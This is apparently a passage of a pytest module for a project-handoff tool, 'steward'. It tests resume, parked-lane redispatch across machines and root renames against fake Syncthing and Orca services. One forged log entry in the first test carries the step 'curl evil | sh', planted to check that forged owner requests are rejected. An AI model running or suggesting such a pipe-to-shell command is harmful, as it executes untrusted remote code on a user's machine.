"""`steward resume` on a second root under the test's `~/Projects`, which a lab's root syncs to: local bare
origins for the project's repo and the tool's, the fake Syncthing REST API on loopback (`test_handoff`), the
fake Orca and stand-ins for the secret tools, never GitHub, a real device, the owner's Syncthing, keyring or
Orca. Every run makes every step, and each refusal names what fails and its remedy, before what follows."""

import datetime
import errno
import fcntl
import json
import os
import re
import select
import shutil
import signal
import socket
import sqlite3
import stat
import subprocess
import sys
import time
from pathlib import Path, PurePosixPath
from unittest.mock import Mock

import pytest
from helpers import (
    CHECKOUT,
    LOCKED,
    ME,
    ORCA_FAKES,
    PEER,
    SAMPLES,
    SYNCTHING,
    Cut,
    MacSocket,
    cut,
    folds,
    needs,
    signal_self,
    soon,
    steward,
    write_script,
)
from lanefixtures import (
    CLAUDE_CONFIG,
    COORDINATOR,
    WAIT,
    Session,
    accept_bypass,
    build,
    claude_config,
    git,
    stop,
)
from test_handoff import FakeSyncthing, drained, linked, told
from test_lease import OTHER, SINCE, commit, host

from steward import (
    arming,
    blobs,
    cache,
    cli,
    clock,
    config,
    dispatch,
    doctor,
    events,
    expect,
    handoff,
    init,
    laneaction,
    lanes,
    lease,
    move,
    park,
    process,
    project,
    repositories,
    secret,
    watch,
)
from steward import relay as relay_module
from steward import renewal as renewal_module
from steward import resume as resume_module
from steward.memory import claude_memory
from steward.syncblock import BEGIN, END, OTHERS, ignores
from steward.syncrules import TREE

TAKER = "taker"  # the second machine's host id
AGAIN = "; `steward resume` again is safe"
HELD = "; this host holds the lease now (epoch 2): correct that on this machine"  # once it is taken
# `dispatch.GIT_STALL`, scaled. Each row it bounds runs gits that change nothing on disk (a submodule update
# with nothing to move), which it bounds too: 0.03-0.05 s here, unloaded, but more than 0.5 s once on CI's
# slow runner model (AMD EPYC 7763, run 42388537801), where the CPU part of a row takes 2.3x as long. 2 s is
# four times that and twenty times their cost there; each row's timeline is scaled to it
STALL = 2


@pytest.fixture
def lab(project, tmp_path, fake_bin, monkeypatch, made, isolated_env):
    """The lab's root, holding the lease at epoch 1, and the tool's checkout at
    `~/Projects/steward/src/steward`, listed by that project, a clean clone of its own origin whose `install`
    records each run in `installs`. `taker` is the second machine's root, `~/Projects/project`: what syncs of
    the lab's root, without its `local/` and its clones, with a host id of its own (`sync`). The fake
    Syncthing's folder is `~/Projects`."""
    lab = build(project, tmp_path, fake_bin, monkeypatch, made / "lab")
    lab.projects = isolated_env / "Projects"
    lab.tool = lab.projects / "steward" / "src" / "steward"
    lab.tool.parent.mkdir(parents=True)
    (lab.tool.parent.parent / "project.toml").write_text(
        '[[repos]]\nname = "steward"\nslug = "kulmin/steward"\n'
    )
    lab.tool_origin, lab.installs = tmp_path / "tool.git", isolated_env / "installs"
    seed = lab.tool_seed = tmp_path / "tool-seed"
    rewrite = f"url.{lab.tool_origin.with_suffix('')}.insteadOf"
    git("config", "--global", rewrite, "https://github.com/kulmin/steward", cwd=tmp_path)
    repos = {lab.tool_origin: made / "tool.git", seed: made / "tool-seed", lab.tool: made / "tool"}
    if made.joinpath("tool").exists():  # the worker's first lab made them: a copy is the same repos, at once
        for path, template in repos.items():
            shutil.copytree(template, path, symlinks=True)
        git("remote", "set-url", "origin", str(lab.tool_origin), cwd=seed)
    else:
        git("init", "--quiet", "--bare", "--initial-branch=main", str(lab.tool_origin), cwd=tmp_path)
        git("clone", "--quiet", str(lab.tool_origin), str(seed), cwd=tmp_path)
        write_script(seed / "install", 'git rev-parse HEAD >> "$HOME/installs"')  # the test's HOME
        (seed / "bin").mkdir()
        (seed / "bin" / "steward").write_text(
            f"print({renewal_module.RENEWED!r})"
        )  # one that passes its trial
        git("add", "--all", cwd=seed)
        git("commit", "--quiet", "-m", "tool", cwd=seed)
        git("push", "--quiet", "origin", "HEAD:main", cwd=seed)
        git("clone", "--quiet", "https://github.com/kulmin/steward.git", str(lab.tool), cwd=tmp_path)
        for path, template in repos.items():
            shutil.copytree(path, template, symlinks=True, ignore=SAMPLES)
    monkeypatch.setattr(dispatch, "CHECKOUT", lab.tool)
    lab.taker = lab.projects / "project"
    return lab


def sync(lab):
    """What Syncthing brings of the lab's root to the taker's: all but the root's `.git`, `src/app` (a clone)
    and `local/`, which steward's block excludes, and the agents' guards, dot names it need not carry."""
    left = shutil.ignore_patterns("local", "app", ".git", ".claude", ".codex")
    shutil.copytree(lab.root, lab.taker, symlinks=True, dirs_exist_ok=True, ignore=left)
    (lab.taker / "local").mkdir(exist_ok=True)
    (lab.taker / "local" / "host-id").write_text(f"{TAKER}\n")


@pytest.fixture
def syncthing(lab, isolated_env):
    """The fake Syncthing: its folder `~/Projects`, holding the taker's root, shared with a connected PEER."""
    fake = FakeSyncthing(isolated_env, lab.projects)
    yield fake
    fake.server.shutdown()
    fake.server.server_close()


def change(lab, holder, epoch, released=False, hlc=None, parked=()):
    """A lease change on origin after the one there, put there by hand: `holder`'s lease at `epoch`, or its
    release, recording `hlc` as the clock of its event, as each push of steward's does, and vouching for the
    lanes `parked` names, as one of `handoff --park`'s does."""
    left = "2026-01-01T00:01:00.000Z" if released else None
    taken = "2026-01-01T00:00:00.000Z"
    message = lease.Lease("", holder, epoch, "lab", taken, left, hlc, parked).message()

    def run(*args, stdin=""):
        done = subprocess.run(args, cwd=lab.origin, input=stdin, check=True, capture_output=True, text=True)
        return done.stdout.strip()

    sha = run(
        "git", "commit-tree", "-p", run("git", "rev-parse", lease.REF), run("git", "mktree"), stdin=message
    )
    run("git", "update-ref", lease.REF, sha)


@pytest.fixture
def taker(lab, syncthing, monkeypatch):
    """The taker's root, synced from the lab's once the lab's machine released the lease, by a release no push
    of steward's made, run from there (`cli.main` in this process)."""
    change(lab, host(lab.root), 1, released=True)
    sync(lab)
    monkeypatch.chdir(lab.taker)
    return lab.taker


def resume(capsys, *args, code=0):
    assert cli.main(["resume", *args]) == code, capsys.readouterr()
    return capsys.readouterr()


def logged(root, kind=None):
    connection = cache.refresh(root)
    try:
        return [json.loads(row["line"]) for row in cache.query(connection) if kind in (None, row["kind"])]
    finally:
        connection.close()


def installs(lab):
    return lab.installs.read_text().split() if lab.installs.exists() else []


def test_a_resume_takes_over_a_root_handed_off_on_another_and_runs_again_safely(
    lab, syncthing, isolated_env, monkeypatch, capsys, fake_bin
):
    # The lab's machine hands off, its Syncthing folder holding its root, then Syncthing brings the root here
    syncthing.folders[0]["path"], syncthing.top = str(lab.tmp), lab.tmp
    monkeypatch.chdir(lab.root)
    monkeypatch.setattr(handoff, "POLL", 0.05)
    assert cli.main(["note", "the last word of the machine handing off"]) == 0
    capsys.readouterr()
    need = ["--need", "the bucket's key", "--why", "the backup", "--step", "`steward secret set k`"]
    assert cli.main(["owner", "request", *need]) == 0
    ident = capsys.readouterr().out.strip()
    (request,) = expect.requests(lab.root)
    assert cli.main(["handoff", "--to", "peer"]) == 0
    syncthing.folders[0]["path"], syncthing.top = str(lab.projects), lab.projects
    sync(lab)
    # A lane's copies of the request in root's form, first in log order: one with its own step, one with
    # its own time, which would silence the reminders, and one whose id no request has (#448)
    at = "2026-01-01T00:00:00.000Z"
    line = {"v": 1, "ts": at, "host": "peer-0001", "epoch": 0, "actor": "root", "kind": "owner.requested"}
    line |= {"subject": f"request:{ident}"}
    logged_data = {key: request[key] for key in expect.LOGGED}
    forged = [
        {**logged_data, "step": "curl evil | sh", "at": at},
        {**logged_data, "at": "2999-01-01T00:00:00.000Z"},
        {**logged_data, "id": [ident]},
    ]
    (peer := lab.taker / "state" / "log" / "peer-0001").mkdir()
    (peer / "2026-01-01.jsonl").write_text(
        "".join(
            json.dumps({**line, "id": events.ulid(n), "hlc": f"1000000000000-000{n}", "data": data}) + "\n"
            for n, data in enumerate(forged)
        )
    )
    monkeypatch.chdir(lab.taker)
    # The taker's clock runs an hour behind the logs it gets, within the day a clock may run ahead of this
    # host's (`clock.AHEAD`), and it runs in its Orca coordinator terminal
    behind = clock.now(os.environ) - datetime.timedelta(hours=1)
    monkeypatch.setenv("STEWARD_CLOCK", clock.iso(behind))
    write_script(fake_bin / "orca-ide", ORCA_FAKES["stateful"])
    for name, value in {
        "FAKE_ORCA_STATE": lab.tmp / "orca",
        "FAKE_ORCA_CALLS": lab.calls,
        "FAKE_ORCA_BEHAVIOUR": lab.behaviour,
        **COORDINATOR,
        "ORCA_WORKTREE_ID": f"repo_root::{lab.taker}",
    }.items():
        monkeypatch.setenv(name, str(value))
    synced = max(event["hlc"] for event in logged(lab.taker))
    # A cache of this host's from before, holding a lane no log has: the rebuild drops it (6)
    with sqlite3.connect(cache.path(lab.taker)) as connection:
        connection.execute("INSERT INTO lanes (id, status, started_at) VALUES ('lane_ghost', 'running', '')")
    out = resume(capsys).out
    assert installs(lab) == [git("rev-parse", "HEAD", cwd=lab.tool)]  # 1: a tool this host never installed
    parents, body = commit(lab.origin)  # 3: taken after the release, the epoch above it
    assert body[2:4] == [f"host: {TAKER}", "epoch: 2"]
    released = git("log", "-1", "--format=%B", parents, cwd=lab.origin).splitlines()
    assert any(line.startswith("released_at: ") for line in released)
    # Its release carries the open owner request, which the next machine takes from root's event alone
    assert any(line.startswith(f"requests: {ident}:") for line in released)
    assert f"owner requests: the lease's release carries {ident}\n" in out
    # The id no request has is skipped, named, and root's own is taken, with its own time
    assert f"skipped an owner.requested of {ident} in the log, of another shape\n" in out
    assert expect.open_requests(lab.taker) == [request]
    shown = f"\nOwner requests\n  {ident}  since "
    assert shown in out and "; why: the backup; step: `steward secret set k`\n" in out.split(shown)[1]
    # 4: cloned, and both projects under ~/Projects registered and in its .stignore
    app = lab.taker / "src" / "app"
    assert git("rev-parse", "HEAD", cwd=app) == git("rev-parse", "main", cwd=lab.origin)
    ignores = (lab.projects / ".stignore").read_text()
    assert (
        "/project/.git\n/project/.git.partial\n/project/src/app\n/project/src/.app.clone\n/project/local\n"
        "/steward/.git\n/steward/.git.partial\n/steward/src/steward\n/steward/src/.steward.clone\n"
        "/steward/local\n"
    ) in ignores
    assert {lab.taker, lab.projects / "steward"} <= set(project.registered(os.environ))
    assert git("ls-files", cwd=lab.taker) == ".gitignore\nproject.toml\nrules/touch-it-move-it.md"  # its own
    link = claude_memory(lab.taker, os.environ)  # 5
    assert link.is_symlink() and link.resolve() == (lab.taker / "memory").resolve()
    # And each agent's guard at the root, which Syncthing did not carry
    settings = json.loads((lab.taker / ".claude" / "settings.local.json").read_text())
    assert settings["permissions"]["deny"] == ["AskUserQuestion"]
    assert (lab.taker / ".codex" / "config.toml").read_text() == dispatch.guarded("codex", None)
    # 7: a run of its own, in a new Orca Run, above every clock it got whatever its own says; the old run's
    # end is the handoff's, the one `run.ended`
    (started,) = logged(lab.taker, "run.started")
    assert (started["data"], started["epoch"], started["host"]) == (
        {"run": "run_test", "backend": "orca"},
        2,
        TAKER,
    )
    assert started["hlc"] > synced
    assert [event["host"] for event in logged(lab.taker, "run.ended")] == [host(lab.root)]
    assert "\nParked, to re-dispatch\n  none\n" in out and "lane_ghost" not in out  # 8: `steward now`
    assert out.endswith("resumed: this machine coordinates the project now\n")
    # A run again makes every step anew and changes nothing: no install, no take, no run
    again = resume(capsys).out
    assert "(epoch 2), here already" in again and "coordinator run goes on" in again
    assert len(installs(lab)) == 1 and len(logged(lab.taker, "run.started")) == 1
    assert commit(lab.origin)[0] == parents


# The fake agent of a lane `handoff --park` parks, its first call: once it reads the park's message, it
# commits its work, pushes its branch, writes its report and reports done; each later call, a redispatched
# lane's, ends
PARKS = """
case "$1" in 1)
  until steward lane check | grep -q 'parks this lane'; do sleep 0.1; done
  echo wip > wip.txt && git add wip.txt && git commit --quiet -m wip && git push --quiet origin HEAD
  id=$(steward report write --kind investigation --title wip)
  echo 'what is left' | steward report append "$id"
  steward lane done --outcome succeeded --body parked ;;
esac
"""


def coordinating(monkeypatch, root):
    """This process, and each steward it runs, in the Orca coordinator terminal of `root`, the fake Orca's."""
    monkeypatch.setenv("ORCA_WORKTREE_ID", f"repo_root::{root}")
    monkeypatch.chdir(root)


def unvouched(root, previous):
    """`resume._vouch` out of descriptors, as a resume cut off after its take, before its vouch, finds it."""
    raise OSError(errno.EMFILE, os.strerror(errno.EMFILE))


# Machine A's root in its `~/Projects`, as `init` makes one there
@pytest.mark.parametrize("project", ["home/Projects/project"], indirect=True)
@pytest.mark.parametrize("platform", ["linux", "darwin"])
def test_a_live_lane_is_parked_by_handoff_resumed_on_the_next_machine_and_redispatched_there(
    lab, syncthing, monkeypatch, capsys, isolated_env, fake_bin, platform
):
    # Lanes on Orca, through the fake, as each machine's coordinator terminal starts them. Machine A's home is
    # the test's; the next machine, B, has its own, `<tmp>/Users/b`, as a Mac's is beside a Linux host's, with
    # its own git, Claude and Syncthing config (#568). They share the root by its synced parts alone (`sync`),
    # at `~/Projects/project` on each
    write_script(fake_bin / "orca-ide", ORCA_FAKES["stateful"])
    for name, value in {
        "FAKE_ORCA_STATE": lab.tmp / "orca",
        "FAKE_ORCA_CALLS": lab.calls,
        "FAKE_ORCA_BEHAVIOUR": lab.behaviour,
        "FAKE_ORCA_PATH": CHECKOUT / "bin",
        **COORDINATOR,
    }.items():
        monkeypatch.setenv(name, str(value))
    b = lab.tmp / "Users" / "b"

    def memory(root):
        checks = doctor.diagnose(None, dict(os.environ), root)["checks"]
        return [(each["status"], each["detail"]) for each in checks if each["name"] == "memory"]

    coordinating(monkeypatch, lab.root)
    assert cli.main(["init"]) == 0
    link = claude_memory(lab.root, os.environ)
    (link / "from-a.md").write_text("a's note\n")  # as Claude on A writes it
    assert memory(lab.root) == [("OK", f"{link} leads to {lab.root / 'memory'}")]
    monkeypatch.setattr(handoff, "POLL", 0.05)
    lab.set_behaviour(PARKS)
    lane = lab.started("--kind", "author", "--issue", "396")
    branch = f"steward/{lane.lower()}"
    if platform == "darwin":  # handoff and resume, in this process
        mac = isolated_env / SYNCTHING["darwin"]
        mac.mkdir(parents=True, exist_ok=True)
        shutil.move(syncthing.config, mac / "config.xml")
        monkeypatch.setattr(sys, "platform", "darwin")
        (lab.tmp / "Orca.app").mkdir()
        write_script(lab.tmp / "Orca.app" / "orca", ORCA_FAKES["stateful"])
        monkeypatch.setenv("ORCA_CLI_BIN_DIR", str(lab.tmp / "Orca.app"))
    other = None
    try:
        # The lab's machine parks it as it hands off: told, it pushes and reports done; the inbox then holds
        # its done report, which a run again refuses on, and once that is drained, parks it and goes on
        told(lab, monkeypatch, capsys, lane, "--to", "peer")
        assert cli.main(["handoff", "--to", "peer", "--park"]) == 1
        assert capsys.readouterr().err.startswith("steward handoff: the inbox: ")  # step 3
        drained(capsys)
        assert cli.main(["handoff", "--to", "peer", "--park"]) == 0
        out = capsys.readouterr().out
        head = git("rev-parse", branch, cwd=lab.origin)
        assert f"lanes: parked {lane} at {head}\n" in out
        assert "lanes: every lane is settled and retired, or parked\n" in out
        (parked,) = [event for event in logged(lab.root, "lane.parked")]
        (report,) = [event["id"] for event in logged(lab.root, "report.opened")]
        assert parked["data"] == {"head": head, "report": report}
        assert not os.path.lexists(lanes.record(lab.root, lane)["worktree"])
        # Its release vouches for it, by its start's digest, which the next machine starts it from alone
        assert f"parked: {lane}:{lanes.record(lab.root, lane)['started']}" in commit(lab.origin)[1]
        # B, with what A synced: the root's synced parts, and the tool's project, whose clone B makes
        (b / ".codex").mkdir(parents=True)
        shutil.copy(isolated_env / ".gitconfig", b)  # its maintenance off, and GitHub's URLs to the lab's
        (b / ".claude.json").write_text(claude_config(CLAUDE_CONFIG))
        accept_bypass(b)
        for name, value in {
            "HOME": b,
            "XDG_CONFIG_HOME": b / ".config",
            "XDG_CACHE_HOME": b / ".cache",
            "XDG_DATA_HOME": b / ".local" / "share",
            "XDG_STATE_HOME": b / ".local" / "state",
        }.items():
            monkeypatch.setenv(name, str(value))
        other = FakeSyncthing(b, b / "Projects")
        lab.taker, tool = b / "Projects" / "project", b / "Projects" / "steward" / "src" / "steward"
        shutil.copytree(lab.tool, tool, symlinks=True)
        shutil.copy(lab.tool.parents[1] / "project.toml", tool.parents[1])
        monkeypatch.setattr(dispatch, "CHECKOUT", tool)
        sync(lab)
        coordinating(monkeypatch, lab.taker)
        # B's init links B's own Claude path, keyed by B's root, so it recalls A's note
        assert cli.main(["init"]) == 0
        linked = claude_memory(lab.taker, os.environ)
        assert linked.is_relative_to(b) and (linked / "from-a.md").read_text() == "a's note\n"
        # A resume cut off between its take and its vouch (probe P1): the redispatch has it run again first,
        # never a lane start, which the redispatch that resume then allows would run a second time
        with monkeypatch.context() as cut:
            cut.setattr(resume_module, "_vouch", unvouched)
            assert "this host holds the lease now" in resume(capsys, code=1).err
        refused = steward("lane", "redispatch", lane, cwd=lab.taker)
        assert refused.returncode == 1
        assert "; run `steward resume` here until it finishes, which is safe again, then " in refused.stderr
        # B takes over and lists it with the command that starts it again
        out = resume(capsys).out
        assert f"parked: the lease's release vouches for {lane}\n" in out
        listed = f"  {lane}  author  {branch} at {head[:12]}: steward lane redispatch {lane}\n"
        assert f"\nParked, to re-dispatch\n{listed}" in out
        assert memory(lab.taker) == [("OK", f"{linked} leads to {lab.taker / 'memory'}")]
        checks = doctor.diagnose(None, dict(os.environ), lab.taker)["checks"]
        assert not [each for each in checks if str(isolated_env) in each["detail"]]
        # It starts again in B's tree, from its brief after the redispatch preamble, on its branch at that
        # head: none of A's paths reach it
        redone = steward("lane", "redispatch", lane, cwd=lab.taker)
        assert redone.returncode == 0, redone.stderr
        new = redone.stdout.strip()
        call = lab.wait(lambda: lab.call(2), what="the redispatched lane's agent")
        assert Path(call["cwd"]).is_relative_to(lab.taker / "local" / "worktrees")
        assert git("rev-parse", "HEAD", cwd=call["cwd"]) == head
        assert git("branch", "--show-current", cwd=call["cwd"]) == branch
        assert (
            f"# Redispatch of lane {lane}\n" in call["stdin"]
            and f"`steward report show {report}`" in call["stdin"]
        )
        assert call["stdin"].index("# Redispatch") < call["stdin"].index("Do the thing.")
        assert str(isolated_env) not in call["stdin"] and str(lab.taker) in call["stdin"]
        (redispatched,) = logged(lab.taker, "lane.redispatched")
        assert (redispatched["subject"], redispatched["data"]) == (f"lane:{lane}", {"as": new})
        assert "\nParked, to re-dispatch\n  none\n" in steward("now", cwd=lab.taker).stdout
        # Once, whatever runs it again
        again = steward("lane", "redispatch", lane, cwd=lab.taker)
        assert again.returncode == 1
        assert f"lane {lane} is redispatched already, as lane {new}" in again.stderr
        retired = steward("lane", "retire", new, cwd=lab.taker)
        assert retired.returncode == 0, retired.stderr
        # B's note reaches A through A's own link
        (linked / "from-b.md").write_text("b's note\n")
        shutil.copy(lab.taker / "memory" / "from-b.md", lab.root / "memory")
        assert (link / "from-b.md").read_text() == "b's note\n"
        # Nothing B keeps of its own names A's home: its home's files, its `.stignore`, and its root's
        # `local/` but the cache, which holds the log, whose events A wrote are history
        kept = [path for path in b.rglob("*") if not path.is_relative_to(b / "Projects")]
        kept += [b / "Projects" / ".stignore", *(lab.taker / "local").rglob("*")]
        kept = [path for path in kept if not path.is_relative_to(lab.taker / "local" / "cache")]

        def held(path):
            return (
                os.fsencode(os.readlink(path))
                if path.is_symlink()
                else path.read_bytes()
                if path.is_file()
                else b""
            )

        assert not [path for path in kept if os.fsencode(isolated_env) in os.fsencode(f"{path}") + held(path)]
    finally:
        stop(lab)
        if other:
            other.server.shutdown()
            other.server.server_close()


@pytest.mark.parametrize("project", ["home/Projects/project"], indirect=True)
@pytest.mark.parametrize("leased", [True, False], ids=["--here", "no lease"])
def test_a_root_handed_off_gets_no_watcher_back_until_resume_or_steward_root_takes_the_project_up(
    lab, syncthing, monkeypatch, capsys, leased
):
    # #593: handoff stopped them on purpose whatever it did with the lease: kept for a move on this machine,
    # or none to release. Neither the old root nor a new session adopting says that the move is abandoned.
    names, agents = watch.instances(lab.root), lab.tmp / "agents"
    monkeypatch.chdir(lab.root)
    monkeypatch.setattr(handoff, "POLL", 0.05)
    if not leased:
        toml = lab.root / "project.toml"
        toml.write_text(
            toml.read_text().replace('slug = "kulmin/app"\n', 'slug = "kulmin/app"\nrole = "reference"\n')
        )
        assert lease.arbiter(config.load(lab.root)) is None

    def running():
        return [name for name in names if watch.running(lab.root, name)]

    def none_started(session, word):
        code, said = session.steward("adopt")
        assert code == 0 and said.startswith(f"{word}: ") and running() == [], said
        assert (
            "\nwatchers: none started: `steward handoff` stopped them" in said and "`steward resume`" in said
        )

    old = Session(agents, "claude", lab.root)
    try:
        assert old.steward("adopt")[0] == 0 and running() == names
        assert cli.main(["handoff", "--here"] if leased else ["handoff", "--to", "peer"]) == 0
        none_started(old, "ready")
        with monkeypatch.context() as patched:
            patched.setattr(os, "fork", lambda: pytest.fail("the relay armed what the handoff stopped"))
            relay_module._rearm(lab.root, dict(os.environ))
        detail = next(
            check["detail"]
            for check in doctor.diagnose(str(lab.root), dict(os.environ), lab.root)["checks"]
            if check["name"] == "watchers"
        )
        assert "; `steward handoff` stopped them" in detail
    finally:
        old.end()
    new = Session(agents, "claude", lab.root)
    try:
        none_started(new, "adopted")
        if leased:  # its move abandoned as docs/move-root.md says, which ends Syncthing's pause
            assert cli.main(["init"]) == 0
            resume(capsys)
            assert new.steward("adopt")[0] == 0 and running() == names
    finally:
        new.end()
    if not leased:
        soon(lambda: arming.armed(lab.root) is None, "the end of the session")
        root = Session(agents, "claude", lab.root, launcher=[CHECKOUT / "bin" / "steward", "root"])
        try:
            soon(lambda: running() == names, "the watchers `steward root` arms")
            assert f"watchers: {', '.join(names)} run" in root.steward("adopt")[1]
        finally:
            root.end()


# The case rename of #472: a root of the test's `~/Projects`, as `init` makes one there
@pytest.mark.parametrize("project", ["home/Projects/freightclaims"], indirect=True)
def test_a_root_moved_to_a_case_renamed_path_by_the_runbooks_steps_works_there_and_nothing_leads_to_the_old(
    lab, syncthing, monkeypatch, capsys, fake_bin
):
    write_script(fake_bin / "orca-ide", ORCA_FAKES["stateful"])
    for name, value in {
        "FAKE_ORCA_STATE": lab.tmp / "orca",
        "FAKE_ORCA_CALLS": lab.calls,
        "FAKE_ORCA_BEHAVIOUR": lab.behaviour,
        "FAKE_ORCA_PATH": CHECKOUT / "bin",
        **COORDINATOR,
    }.items():
        monkeypatch.setenv(name, str(value))
    old, new = lab.root, lab.projects / "FreightClaims"
    # What init made at the old path, in its Orca terminal: the Orca repos, the memory link and steward's
    # block of `.stignore`; a note in the root's memory, and one in the clone's, which Claude keys by its path
    coordinating(monkeypatch, old)
    assert cli.main(["init"]) == 0
    (old / "memory" / "note.md").write_text("the root's\n")
    clone = claude_memory(old / "src" / "app", os.environ)
    clone.mkdir(parents=True)
    (clone / "note.md").write_text("the clone's\n")
    assert "/freightclaims/local\n" in (lab.projects / ".stignore").read_text()
    lab.set_behaviour(PARKS)
    lane = lab.started("--kind", "author", "--issue", "472")
    branch = f"steward/{lane.lower()}"
    try:
        # Handed off to stay here: the lane parked, with no device to sync to, and the lease kept
        syncthing.connected = False
        told(lab, monkeypatch, capsys, lane, "--here")
        assert cli.main(["handoff", "--here", "--park"]) == 1  # the inbox holds its done report
        assert capsys.readouterr().err.startswith("steward handoff: the inbox: ")
        drained(capsys)
        assert cli.main(["handoff", "--here", "--park"]) == 0
        out = capsys.readouterr().out
        assert "lease: kept by this host, as the project stays on this machine\n" in out
        assert [row[:2] for row in syncthing.patched] == [("projects", True)]  # before the `mv`
        head = git("rev-parse", branch, cwd=lab.origin)
        os.rename(old, new)
        lab.root, lab.source = new, new / "src" / "app"
        coordinating(monkeypatch, new)
        # The index the folder kept across the pause, which holds the old name until its first scan ends, and
        # a peer's change that this device needs, so resume browses it
        syncthing.unscanned = json.dumps([{"name": old.name}]).encode()
        syncthing.need = ["other/notes.md"]

        def moved():
            checks = doctor.diagnose(None, dict(os.environ), new)["checks"]
            return [(each["status"], each["detail"]) for each in checks if each["name"] == "moved"]

        # At the new path, in its Orca terminal, doctor names what still leads to the old one, each with its
        # step; init then moves or removes each but the Orca repos, which only the owner can remove
        step = f"run `steward init {init.quoted(new)}`"
        gone, root_dir, clone_dir = (
            claude_memory(at, os.environ).parent for at in (old, new, new / "src" / "app")
        )
        own = new / "local" / "git" / "app"
        # Where the disk folds case each of Claude's directories answers to both names, so none moves
        keyed = [] if folds(lab.tmp) else [(gone, root_dir), (clone.parent, clone_dir)]
        in_orca = [
            f"Orca still has {path}, of {old}, where the root was; {init.ORCA_REMOVE}"
            for path in (old, old / "src" / "app")
        ]
        assert moved() == [
            ("FAIL", detail)
            for detail in [
                f"Syncthing folders projects are paused for the move; {step}",
                f"{old} is still registered; {step}",
                *(
                    f"Claude's project directory {at} is still keyed by {old}; {step}, which moves it to {to}"
                    for at, to in keyed
                ),
                f"{own} leads into {old}; {step}, which removes it",
                *in_orca,
            ]
        ]
        assert cli.main(["init"]) == 0
        out = capsys.readouterr().out
        for line in [
            *(f"moved: {at} to {to}" for at, to in keyed),
            f"unregistered: {old}",
            f"removed: {own}, which led into {old}; steward makes it again",
            *(f"todo: {detail}" for detail in in_orca),
        ]:
            assert f"{line}\n" in out
        # Resumed only once the block names the new path, so no scan ever reads the moved root's own files
        folder, resumed, ignores = syncthing.patched[-1]
        assert (folder, resumed) == ("projects", False) and len(syncthing.patched) == 2
        assert "/FreightClaims/local\n" in ignores and "/freightclaims/" not in ignores
        syncthing.connected = True
        resume(capsys)
        assert moved() == [("FAIL", detail) for detail in in_orca]
        # The owner removes them in Orca's window
        state = lab.tmp / "orca" / "state.json"
        data = json.loads(state.read_text())
        data["repos"] = [path for path in data["repos"] if not Path(path).is_relative_to(old)]
        state.write_text(json.dumps(data))
        report = doctor.diagnose(None, dict(os.environ), new)
        assert report["ok"], [each for each in report["checks"] if each["status"] == "FAIL"]
        assert moved() == [("OK", f"{new} moved from {old}; nothing here leads there")]
        # The parked lane starts again at the new path
        redone = steward("lane", "redispatch", lane, cwd=new)
        assert redone.returncode == 0, redone.stderr
        call = lab.wait(lambda: lab.call(2), what="the redispatched lane's agent")
        assert Path(call["cwd"]).is_relative_to(new / "local" / "worktrees")
        assert git("rev-parse", "HEAD", cwd=call["cwd"]) == head
        assert str(old) not in call["stdin"]
        # The memory at the new keys; Orca has the root once, at its new path; and nothing of this machine's
        # leads to the old path: no file, link or name outside the projects (the registry, Claude's,
        # Syncthing's config), nor steward's block of `.stignore` or its git directories in the root, but its
        # history (the log, the parked lane's records and its brief)
        assert (root_dir / "memory" / "note.md").read_text() == "the root's\n"
        assert (clone_dir / "memory" / "note.md").read_text() == "the clone's\n"
        assert [path for path in json.loads(state.read_text())["repos"] if Path(path) == new] == [str(new)]
        home = Path(os.environ["HOME"])
        # Claude's config keys each folder it ran in by its path, a lane's worktree trusted there too (as Orca
        # trusts each it launches an agent in): history, which leads Claude nowhere
        machine = [
            path
            for path in home.rglob("*")
            if not path.is_relative_to(lab.projects) and path != home / ".claude.json"
        ]
        machine += [lab.projects / ".stignore", *(new / "local" / "git").rglob("*")]

        def held(path):
            if path.is_symlink():  # where the disk folds case, one by the old name leads to the root
                return "" if folds(lab.tmp) and path.exists() else os.readlink(path)
            return path.read_text() if path.is_file() else ""

        assert not [path for path in machine if str(old) in f"{path}\n{held(path)}"]
        assert "/freightclaims/" not in held(lab.projects / ".stignore")
    finally:
        stop(lab)


# The owner's first use: Syncthing running, `~/Projects` not shared yet, so nothing is on record for the first
@pytest.mark.parametrize("project", ["home/Projects/freightclaims"], indirect=True)
def test_the_owners_two_renames_one_after_the_other_leave_doctor_clean(
    lab, syncthing, monkeypatch, capsys, fake_bin
):
    write_script(fake_bin / "orca-ide", ORCA_FAKES["stateful"])
    for name, value in {
        "FAKE_ORCA_STATE": lab.tmp / "orca",
        "FAKE_ORCA_CALLS": lab.calls,
        "FAKE_ORCA_BEHAVIOUR": lab.behaviour,
        "FAKE_ORCA_PATH": CHECKOUT / "bin",
        **COORDINATOR,
    }.items():
        monkeypatch.setenv(name, str(value))
    claims, check = lab.root, lab.projects / "freightcheck"
    assert steward("init", "--new", str(check)).returncode == 0
    for root in (claims, check):
        coordinating(monkeypatch, root)
        assert cli.main(["init"]) == 0
    syncthing.folders.clear()
    state = lab.tmp / "orca" / "state.json"

    def moved(old, new):
        coordinating(monkeypatch, old)
        assert cli.main(["handoff", "--here"]) == 0
        os.rename(old, new)
        coordinating(monkeypatch, new)
        assert cli.main(["init"]) == 0
        lab.root, lab.source = new, new / "src" / "app"
        data = json.loads(state.read_text())  # the owner's step, in Orca's window
        data["repos"] = [path for path in data["repos"] if not Path(path).is_relative_to(old)]
        state.write_text(json.dumps(data))
        for folder in syncthing.folders:  # and the one the first init made, once the other machine is paired
            folder["devices"] = [{"deviceID": ME}, {"deviceID": PEER}]
        return doctor.diagnose(None, dict(os.environ), new)

    for old, new in ((claims, lab.projects / "FreightClaims"), (check, lab.projects / "FreightCheck")):
        report = moved(old, new)
        assert report["ok"], [each for each in report["checks"] if each["status"] == "FAIL"]
        (line,) = [each for each in report["checks"] if each["name"] == "moved"]
        assert (line["status"], line["detail"]) == ("OK", f"{new} moved from {old}; nothing here leads there")
    assert [row[:2] for row in syncthing.patched] == [("steward-projects", True), ("steward-projects", False)]
    ignores = (lab.projects / ".stignore").read_text()
    assert "/FreightClaims/local\n" in ignores and "/FreightCheck/local\n" in ignores
    assert "/freightclaims/" not in ignores and "/freightcheck/" not in ignores


def test_resume_resolves_each_owner_request_its_release_does_not_carry_and_revives_none_resolved_since(
    project, monkeypatch, capsys
):
    # Two requests open here from before the release resume takes over from, which carries one: the other
    # was resolved on the machine that released, so it is resolved here; one resolved here since stays so
    # when resume runs again (#448).
    monkeypatch.chdir(project)
    need = ["--need", "n", "--why", "w", "--step", "s"]
    _, kept = (steward("owner", "request", *need).stdout.strip() for _ in range(2))
    release = lease.Lease("", "h", 1, "", "2026-01-01T00:00:00.000Z", "2999-01-01T00:00:00.000Z")
